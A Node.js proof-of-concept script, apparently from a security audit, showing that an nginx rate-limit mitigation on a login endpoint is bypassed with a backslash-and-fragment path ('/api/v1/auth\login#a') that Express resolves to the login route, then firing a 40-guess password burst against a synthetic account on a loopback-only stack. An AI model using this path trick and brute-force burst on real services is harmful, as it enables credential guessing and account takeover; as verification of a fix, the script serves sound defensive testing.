#!/usr/bin/env node
// BKP-005: the login mitigation for 0.3.0 (deploy/mitigations/xff-0.3.0) is bypassed.
//   node BKP-005.mjs http://127.0.0.1:<web port>      (LOCAL stack only: 0.3.0 + mitigation, registration open)
// nginx applies limit_conn only to the NORMALISED path that matches ^/api/v1/auth/login/?$, but
// forwards the RAW target. For "/api/v1/auth\login#a" nginx sees a backslash (no match) while
// Express (parseurl -> url.parse, because of "#") turns it into "/api/v1/auth/login".
// Creates one synthetic victim, hides the right password at position 31 of one burst of 40
// guesses. Exit 1 = bypass present (more than 8 guesses evaluated in one burst).
import http from 'node:http';
const BASE = new URL(process.argv[2] ?? 'http://127.0.0.1:18095');
if (BASE.hostname !== '127.0.0.1') { console.error('refused: loopback only'); process.exit(2); }
const send = (path, body) => new Promise((resolve) => {
  const data = JSON.stringify(body);
  const req = http.request({ host: BASE.hostname, port: BASE.port, method: 'POST', path, agent: false, headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(data) } }, (res) => { res.resume(); res.on('end', () => resolve({ status: res.statusCode, session: Boolean(res.headers['set-cookie']?.some((c) => c.startsWith('home_erp_session='))) })); });
  req.on('error', () => resolve({ status: 0 }));
  req.end(data);
});
const runs = Number(process.argv[3] ?? 3);
let bypassed = 0;
for (let run = 1; run <= runs; run++) {
  const email = `vitima-${Date.now()}-${run}@exemplo.invalid`;
  const password = `dummy-segredo-sintetico-${run}-${Math.random().toString(36).slice(2, 10)}`;
  const reg = await send('/api/v1/auth/register', { email, password, displayName: 'Vitima Sintetica' });
  if (reg.status >= 300) { console.error('register failed', reg.status); process.exit(2); }
  const answers = await Promise.all(Array.from({ length: 40 }, (_, i) => send('/api/v1/auth\\login#a', { email, password: i === 30 ? password : `fake-wrong-${i}-xxxx` })));
  const evaluated = answers.filter((a) => a.status === 401 || a.status === 200).length;
  console.log(`run ${run}: evaluated ${evaluated}/40, refused ${answers.filter((a) => a.status === 429).length}; guess #31 (right password): HTTP ${answers[30].status}, session cookie: ${answers[30].session}`);
  if (evaluated > 8 && answers[30].status === 200) bypassed++;
}
console.log(`bypass in ${bypassed}/${runs} runs`);
process.exit(bypassed ? 1 : 0);
